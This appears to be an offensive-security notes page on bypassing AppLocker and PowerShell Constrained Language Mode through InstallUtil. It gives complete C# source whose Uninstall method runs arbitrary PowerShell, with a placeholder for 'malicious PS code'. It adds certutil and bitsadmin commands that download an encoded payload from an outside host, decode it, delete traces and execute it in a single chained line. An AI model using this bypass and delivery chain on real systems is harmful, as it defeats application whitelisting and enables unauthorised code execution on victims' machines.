# Bypass CLM and AppLocker

## InstallUtil

### C# Code

```csharp
using System;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using System.Threading.Tasks;
using System.Management.Automation;
using System.Management.Automation.Runspaces;
using System.Configuration.Install;

namespace appbypassinstallutil
{
    internal class Program
    {   
        static void Main(string[] args)
        {   
            Console.WriteLine("This is the main method which is a decoy");
        }   
    }   

    [System.ComponentModel.RunInstaller(true)]
    public class Sample : System.Configuration.Install.Installer
    {   
        public override void Uninstall(System.Collections.IDictionary savedState)
        {   
            // Add Malicious PS code here
            String cmd = "$ExecutionContext.SessionState.LanguageMode | Out-File -FilePath C:\\Users\\vuln\\test.txt";
            Runspace rs = RunspaceFactory.CreateRunspace();
            rs.Open();

            PowerShell ps = PowerShell.Create();
            ps.Runspace = rs; 
            ps.AddScript(cmd);
            ps.Invoke();
            rs.Close();
        }   
    }   
}
```

### Use InstallUtil.exe

```bash
C:\>C:\Windows\Microsoft.NET\Framework64\v4.0.30319\installutil.exe /logfile= /LogToConsole=false /U C:\Users\student\Desktop\appbypassinstallutil.exe
```

## Tricks to Transfer File

### certutil / bitsadmin

```bash
C:\>certutil -encode C:\Users\vuln\Desktop\appbypassinstallutil.exe file.txt
```

```bash
C:\>bitsadmin /Transfer myJob http://192.168.0.74/file.txt C:\Users\student\enc.txt
```

```bash
C:\Users\student>certutil -decode enc.txt appbypassinstallutil.exe
```

```bash
C:\>C:\Windows\Microsoft.NET\Framework64\v4.0.30319\installutil.exe /logfile= /LogToConsole=false /U C:\Users\student\appbypassinstallutil.exe
```

### Combine All Together

```bash
C:\>bitsadmin /Transfer myJob http://192.168.0.74/file.txt C:\Users\student\enc.txt && certutil -decode C:\users\student\enc.txt C:\users\student\appbypassinstallutil.exe && del C:\users\student\enc.txt && C:\Windows\Microsoft.NET\Framework64\v4.0.30319\installutil.exe /logfile= /LogToConsole=false /U C:\users\student\appbypassinstallutil.exe
```
